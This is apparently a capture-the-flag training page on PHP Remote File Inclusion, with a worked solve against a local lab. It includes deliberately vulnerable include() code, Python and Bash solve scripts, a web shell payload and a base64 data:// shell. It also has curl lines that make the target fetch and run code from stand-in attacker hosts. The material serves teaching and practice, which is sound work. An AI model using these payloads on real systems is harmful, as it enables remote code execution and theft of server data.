# Remote File Inclusion (RFI)

> **Category:** Web · Server-side · **Difficulty:** Beginner → Intermediate · **Lab demo:** `solves/s17_rfi.py` (verified ✔, real PHP 8.3 with `allow_url_include=1`)
> **Related:** [16 LFI](../../challenge-types/local-file-inclusion/README.md) · [15 SSRF](../../challenge-types/server-side-request-forgery/README.md)
> **Practice first:** exercise W17 in [EXERCISES.md](../../scripts/lab/EXERCISES.md) (local lab). The worked example below is its solution.

## Overview
- **What:** An inclusion function accepts a **URL**, so the server downloads *your* file and executes it as code. It needs PHP's `allow_url_include=On` (off by default since PHP 5.2), or an equivalent "load plugin/template from URL" feature in other stacks.
- **Objective:** Immediate remote code execution.
- **Concepts:** Include semantics with remote streams, attacker-hosted payloads, execution context.
- **Why organisers use it:** It's a direct path to RCE that teaches the include-versus-read distinction and payload hosting.
- **Difficulty:** Beginner once identified; Intermediate when filters block `http://`.

## Recognition
- **Parameters:** as for LFI (`?page=`, `?skin=`, `?template=`, `?lang=`), but the value *looks like* or *accepts* a URL; or a feature literally says "load theme from URL".
- **Test:** host a harmless PHP file that prints a computed value (`<?php echo 7*6; ?>`) and include it. **`42` in the response means execution.** Seeing `7*6` (source printed) means it was read, not executed (SSRF-ish, or a non-PHP include).
- **Different from [15 SSRF](../../challenge-types/server-side-request-forgery/README.md):** SSRF returns or triggers a fetch; RFI runs the fetched content as code.

## Prerequisites
- **Essential:** PHP's `include` executes `<?php … ?>` blocks in any included stream; text outside them is printed verbatim. Hosting: your file must be served as **plain text**, never executed by *your* server (serve `.txt`, not `.php`).
- **Helpful:** If `http://` is filtered, try `ftp://`, `data://` (needs the same setting), `\\attacker\share\x.php` (SMB/UNC on Windows targets), or case variants (`HTTP://`).
- **Advanced:** Execution context: `__FILE__`/`__DIR__` inside the remote file refer to the **remote URL**, not the victim's filesystem. Use `getcwd()`, `$_SERVER['SCRIPT_FILENAME']` and absolute paths.

## Tools
| Tool | Use | Note |
|---|---|---|
| Any static host | Serve your payload as text | `python3 -m http.server 8000` in a folder with `x.txt`; ngrok for public CTFs |
| curl | Trigger inclusion | `curl 'http://t/theme.php?skin=http://ATTACKER:8000/x.txt'` |
| Payload | Minimal, then reconnaissance, then targeted | start with `echo 7*6` |

### Scripts and automation
- **Payload hosting:** keep a folder of ready payloads and serve it with `python3 -m http.server 8000`:
  - `probe.txt`: `<?php echo 'RFI-'.(7*6); ?>`
  - `where.txt`: `<?php echo getcwd(),"\n",$_SERVER['SCRIPT_FILENAME'],"\n",implode(",",scandir(dirname($_SERVER['SCRIPT_FILENAME']))),"\n",ini_get('disable_functions'); ?>`
  - `cmd.txt`: `<?php system($_GET['c']); ?>` → `?skin=http://you/cmd.txt&c=id`
- The lab's `host_page()` helper does the same through the attacker box.

## Solving workflow
1. **Confirm URL inclusion with an arithmetic marker** (prints `42` only if executed).
2. **Reconnaissance payload:** print where you are: `getcwd()`, `$_SERVER['SCRIPT_FILENAME']`, `scandir(dirname($_SERVER['SCRIPT_FILENAME']))`, `ini_get('disable_functions')`.
3. **Targeted payload:** read the flag with `file_get_contents(absolute path)`, or run commands (`system('ls /')`) if not disabled.
4. **If `system` etc. are disabled:** use PHP file functions (`scandir`, `file_get_contents`, `glob`) which are rarely disabled.

## Worked example (verified in the local lab)
**Challenge (fictional):** *"Customise the site with any skin file, even remote ones! (We enabled allow_url_include for flexibility.)"* Target: `http://localhost:5007/theme.php?skin=`.

**Vulnerable code** (`php/theme.php`):
<!-- BEGIN lab-source php/theme.php -->
_Vulnerable code: `challenges/web/scripts/lab/php/theme.php`_

```php
<?php
// 17 REMOTE FILE INCLUSION: ?skin=<url of a theme file>
// Server runs with allow_url_include=On (the misconfiguration this demo needs).
$skin = $_GET['skin'] ?? 'default_skin.txt';
include($skin);
```
<!-- END lab-source php/theme.php -->

**Solve script:**
<!-- BEGIN demo-code s17 -->
_File: `challenges/web/scripts/lab/solves/s17_rfi.py`_

```python
"""17 Remote File Inclusion (PHP, allow_url_include=On): include a file from our server."""
import requests
from common import PHP, step, show, host_page, find_flag, done

step("Normal use: ?skin=default_skin.txt")
show("default", requests.get(f"{PHP}/theme.php").text)

step("Is a URL accepted? Host a harmless marker first")
marker_url = host_page("probe.txt", "<?php echo 'RFI-' . (7*6); ?>")
r = requests.get(f"{PHP}/theme.php", params={"skin": marker_url})
show("marker", r.text)
step("'RFI-42' means our PHP was executed (not just printed). Where are we on disk?")
where_url = host_page("where.txt", "<?php echo __DIR__, ' | ', getcwd(), ' | ', "
                      "basename($_SERVER['SCRIPT_FILENAME']), ' | ', "
                      "implode(',', scandir(dirname($_SERVER['SCRIPT_FILENAME']))); ?>")
show("where", requests.get(f"{PHP}/theme.php", params={"skin": where_url}).text)
step("__DIR__ is the ATTACKER URL (the included file's location), so use SCRIPT_FILENAME")

shell_url = host_page("read.txt", "<?php echo file_get_contents("
                      "dirname($_SERVER['SCRIPT_FILENAME']) . '/rfi_flag.txt'); ?>")
r = requests.get(f"{PHP}/theme.php", params={"skin": shell_url})
show("response", r.text)
done(find_flag(r.text))
```
<!-- END demo-code s17 -->

**Actual output:**
<!-- BEGIN demo-output s17 -->
```text
$ python3 solves/s17_rfi.py
[*] Normal use: ?skin=default_skin.txt
    default: <style>body{font-family:sans-serif}</style>
[*] Is a URL accepted? Host a harmless marker first
    marker: RFI-42
[*] 'RFI-42' means our PHP was executed (not just printed). Where are we on disk?
    where: http://localhost:5001/page | /home/claude/ctf-team-knowledge/challenges/web/scripts/lab/php | theme.php | .,..,about.php,config.php,default_skin.txt,home.php,index.php,rfi_flag.txt,router.php,theme.php,upload.php,upload_flag.txt,uploads
[*] __DIR__ is the ATTACKER URL (the included file's location), so use SCRIPT_FILENAME
    response: FLAG{include_over_http_is_rce}
[+] FLAG: FLAG{include_over_http_is_rce}
```
<!-- END demo-output s17 -->

**Interpretation:** `RFI-42` proves execution. The **recon payload is the lesson:** `__DIR__` printed `http://localhost:5001/page` (the attacker's URL), so a payload using `__DIR__ . '/rfi_flag.txt'` would look on the attacker server and fail. *(Our first version of this solve did exactly that and failed; the fix was this recon step.)* `getcwd()` and `SCRIPT_FILENAME` show the real location and the directory listing shows `rfi_flag.txt`. Reading it via `dirname($_SERVER['SCRIPT_FILENAME'])` returns the flag.

**Why it works:** With `allow_url_include=On`, `include` fetches over HTTP and executes the result in the victim's PHP process. That's full code execution as the web-server user.

### Kali terminal solution

The same lab challenge solved from a Kali Linux terminal with standard tools (verified: the script below is run by `run_all.py` and must print the flag, see `RESULTS.md`).

<!-- BEGIN demo-kali s17 -->
_File: `challenges/web/scripts/lab/solves/s17_rfi.sh` (run from `solves/`)_

```bash
#!/usr/bin/env bash
# 17 RFI from a Kali terminal: host PHP as .txt on our server (here: the lab attacker box; on Kali: python3 -m http.server),
# prove execution, read the flag via SCRIPT_FILENAME (__DIR__ would point to OUR server for remote code).
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
A=http://localhost:5001; U=http://localhost:5007/theme.php
host() { curl -s -X POST --data-binary "$2" "$A/page/$1" | jq -r .url; }
probe=$(host probe.txt "<?php echo 'RFI-' . (7*6); ?>")
curl -s -G $U --data-urlencode "skin=$probe"; echo "   <- code executed"
read=$(host read.txt "<?php echo file_get_contents(dirname(\$_SERVER['SCRIPT_FILENAME']) . '/rfi_flag.txt'); ?>")
curl -s -G $U --data-urlencode "skin=$read" | tee /tmp/wk/w17; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w17 | head -1)"
```
<!-- END demo-kali s17 -->

Output of the verified run:

<!-- BEGIN demo-kali-output s17 -->
```text
$ bash solves/s17_rfi.sh
RFI-42   <- code executed
FLAG{include_over_http_is_rce}

[+] FLAG: FLAG{include_over_http_is_rce}
```
<!-- END demo-kali-output s17 -->

## Troubleshooting and advanced approaches

### Common mistakes and dead ends
- **Serving `.php` from your own PHP-enabled server:** *your* server executes it and the victim includes the output. Serve as `.txt`.
- **`__DIR__`/relative paths:** resolve against the remote URL. Use `getcwd()`/`SCRIPT_FILENAME`.
- **Appended `.php`:** the include becomes `http://you/x.txt.php`. Name your file accordingly, or add `?` (`http://you/x.txt?` makes `.php` part of the query string).
- **Outbound blocked:** the target may not reach the internet. Use a host reachable from the target (CTF-provided, or the challenge's own upload feature + LFI).
- **Dead end:** marker prints literally or nothing is fetched. Not RFI; fall back to LFI techniques.

### Advanced techniques and variations
- **`data://` RFI without hosting:** `?page=data://text/plain;base64,PD9waHAgc3lzdGVtKCRfR0VUWydjJ10pOz8+&c=id`.
- **UNC paths on Windows:** `\\attacker\share\x.php` uses SMB even when `allow_url_include` is off (when SMB egress is allowed).
- **Non-PHP analogues:** Python "plugin" loaders that `exec(requests.get(url).text)`, Node `require(downloadedPath)`, Java remote class loading (Log4Shell-style JNDI).

## Quick reference
| | |
|---|---|
| **Recognise** | include-style parameter accepts URLs; "remote", "theme", "skin", "plugin" |
| **First 3 actions** | host `probe.txt` (`7*6`) · include it → `42`? · recon payload (cwd, SCRIPT_FILENAME, listing) |
| **Tools** | python http.server/ngrok, curl |
| **Key payloads** | `?skin=http://YOU/probe.txt` · `?skin=http://YOU/cmd.txt&c=cat+/flag*` · `?page=data://text/plain;base64,…` |
| **Next steps** | RCE → find & read flag |
| **Pitfalls** | serving .php, `__DIR__`, appended suffix (use trailing `?`), egress blocked |
